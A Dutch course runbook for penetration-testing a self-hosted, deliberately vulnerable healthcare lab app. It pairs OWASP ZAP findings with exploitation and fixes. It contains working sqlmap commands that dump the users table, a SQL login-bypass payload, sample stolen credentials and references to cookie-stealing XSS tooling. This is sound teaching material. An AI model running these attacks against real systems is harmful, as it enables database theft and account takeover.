# Vulnerability scanning & exploitatie — HealthBridge-lab

**Les:** Application Security / DevSecOps (penetration testing, DAST, vuln management)
**Doelwit:** de eigen HealthBridge-lab-app (lokaal `http://localhost:8080` of de Azure-URL)

Deze runbook beschrijft de keten **scannen → kwetsbaarheden opsporen → exploiteren**
met Windows-tools, en koppelt elke bevinding aan een exploit en een fix.

> ⚠️ Alleen voor de eigen, geautoriseerde labomgeving. Nooit tegen systemen
> waarvoor je geen toestemming hebt.

---

## Tooloverzicht (Windows)

| Fase | Tool | Rol |
|------|------|-----|
| Ontdekken (DAST, GUI) | **OWASP ZAP** | automatische web-scan; vindt SQLi, XSS, ontbrekende cookie-flags |
| Ontdekken (alternatief) | **Burp Suite Community** | proxy + scanner, industriestandaard |
| Exploiteren — SQLi | **sqlmap** | bevestigt en exploiteert SQL injection, dumpt de database |
| Exploiteren — overige | `red-team/tools/phantom_med.py`, `live_capture.py` | eigen tooling (bypass, session capture) |

Aanrader: **ZAP** om te ontdekken (zit al in de CI-pipeline als DAST → mooie rode
draad) en **sqlmap** om de SQLi te exploiteren.

---

## 1. OWASP ZAP — ontdekken

### Installatie (Windows)
```powershell
winget install ZAP.ZAP      # of download van https://www.zaproxy.org/download/
```
ZAP vereist Java (wordt meegeleverd in de Windows-installer).

### Automatische scan (GUI)
1. Start de app: `cd app; docker compose up -d`
2. Open ZAP → **Quick Start** → **Automated Scan**
3. URL to attack: `http://localhost:8080` → **Attack**
4. ZAP spidert de site en voert een active scan uit. Bekijk het tabblad **Alerts**.

### Verwachte bevindingen
| Alert | Locatie | Komt overeen met |
|-------|---------|------------------|
| SQL Injection | `/search`, `/login` | A03 / CWE-89 |
| Cross Site Scripting (Stored) | `/notes`, `/announcement`* | A03 / CWE-79 |
| Cookie without HttpOnly flag | session-cookie* | A05 / CWE-1004 |
| Application Error Disclosure | `/search` | A05 / CWE-209 |

\* XSS-banner en HttpOnly-bevindingen verschijnen alleen wanneer je de app van de
branch `feature/mitm-session-capture` draait (daar zijn die kwetsbaarheden ingebouwd).

### Headless / automatiseerbaar (optioneel)
```powershell
docker run --rm --network host ghcr.io/zaproxy/zaproxy:stable `
  zap-baseline.py -t http://localhost:8080 -r zap-report.html
```

---

## 2. sqlmap — SQL injection exploiteren

### Installatie
```powershell
pip install sqlmap        # draai daarna met het commando: sqlmap
```

### Stap 1 — sessiecookie ophalen
`/search` vereist een login. Haal snel een geldige cookie op (PowerShell):
```powershell
$body = @{ username = "admin"; password = "admin123" }
$r = Invoke-WebRequest http://localhost:8080/login -Method POST -Body $body -SessionVariable s
$cookie = $s.Cookies.GetCookies("http://localhost:8080")["session"].Value
$cookie
```
(De bypass `username=' OR '1'='1' --` werkt ook, als je geen geldig account hebt.)

### Stap 2 — SQLi detecteren
```powershell
sqlmap -u "http://localhost:8080/search?name=Janssen" --cookie="session=$cookie" `
  --dbms=sqlite -p name --batch
```
Getest resultaat: parameter `name` is injecteerbaar via **boolean-based blind** én
**UNION query (5 kolommen)**; back-end **SQLite**.

### Stap 3 — database dumpen
```powershell
# alle tabellen tonen
sqlmap -u "http://localhost:8080/search?name=Janssen" --cookie="session=$cookie" --dbms=sqlite -p name --batch --tables

# de gebruikerstabel (credentials) dumpen
sqlmap -u "http://localhost:8080/search?name=Janssen" --cookie="session=$cookie" --dbms=sqlite -p name --batch --dump -T users
```
Getest resultaat — volledige `users`-tabel met plaintext-wachtwoorden:
```
| id | role   | password      | username     |
| 1  | admin  | admin123      | admin        |
| 2  | doctor | Peeters!456   | dr.peeters   |
| ...                                         |
```

### (Optioneel) tegen /login
```powershell
sqlmap -u "http://localhost:8080/login" --data="username=a&password=a" -p username --batch --dbms=sqlite
```

---

## 3. Van scan naar exploit — de keten

```
ZAP: "SQL Injection op /search"      -> sqlmap --dump -T users   -> credentials buit
ZAP: "Stored XSS op /announcement"   -> live_capture.py --vector banner -> session cookie buit
ZAP: "Cookie without HttpOnly"       -> maakt de XSS-cookiediefstal mogelijk
ZAP: "Error Disclosure op /search"   -> versnelt de sqlmap error-based detectie
```

---

## 4. Remediatie per bevinding

| Bevinding | Fix |
|-----------|-----|
| SQL injection | geparametriseerde queries (`cursor.execute(sql, params)`) |
| Stored XSS | output escapen (geen `\| safe`); Content-Security-Policy |
| Cookie zonder HttpOnly | `SESSION_COOKIE_HTTPONLY = True` (+ `SECURE`, `SAMESITE`) |
| Error disclosure | generieke foutpagina; `debug=False` in productie |

Zie ook `docs/remediatie-rapport.md` en de CI-pipeline
(`.github/workflows/security-pipeline.yml`) die ZAP al als DAST-stap draait.
